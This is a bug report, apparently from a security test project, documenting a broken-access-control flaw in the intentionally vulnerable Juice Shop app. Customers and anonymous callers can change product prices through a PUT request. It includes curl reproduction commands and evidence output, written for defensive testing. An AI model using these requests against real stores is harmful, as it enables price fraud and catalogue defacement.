# JS-017 Any customer can change product prices

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S1 Critical                                                                                                                |
| Priority    | P1                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-29                                                                                                                      |
| OWASP       | A01:2025 Broken Access Control · API5:2023 Broken Function Level Authorization                                             |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/access-control.spec.ts` (`DEFECTS.productTampering`)                                         |

## Preconditions

One signed-in customer (A). The steps re-send the product's current price, so the shop's data does not change; a
real attacker would send any price.

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
PRICE=$(curl -s "$BASE/api/Products/1" | jget data.price)
echo "current price: $PRICE"
# As customer A:
curl -s -w '\nHTTP %{http_code}\n' -X PUT "$BASE/api/Products/1" -H "Authorization: Bearer $TOKEN_A" \
  -H 'Content-Type: application/json' -d "{\"price\":$PRICE}"
# With no token at all:
curl -s -o /dev/null -w 'guest: HTTP %{http_code}\n' -X PUT "$BASE/api/Products/1" -H 'Content-Type: application/json' \
  -d "{\"price\":$PRICE}"
```

## Expected

HTTP 401 for a guest and HTTP 403 for a customer. Changing the catalogue is an administrator function, as
`DELETE /api/Products/<id>` already is (refused for everyone).

## Actual

HTTP 200 for the customer and also for an anonymous request, with the saved product record in the body. The steps
re-send the current price on purpose, so `updatedAt` stays the same; on an instance of your own, send another value
and read the product back to see it stored.

## Evidence

```text
current price: 1.99
{"status":"success","data":{"id":1,"name":"Apple Juice (1000ml)","description":"The all-time classic.","price":1.99,"deluxePrice":0.99,"image":"apple_juice.jpg","createdAt":"2026-12-07T11:53:17.347Z","updatedAt":"2026-12-07T12:26:18.323Z","deletedAt":null}}
HTTP 200
guest: HTTP 200
```

## Impact

Anyone, signed in or not, can set any product's price, name or description, then buy at that price or deface the
catalogue for every customer.
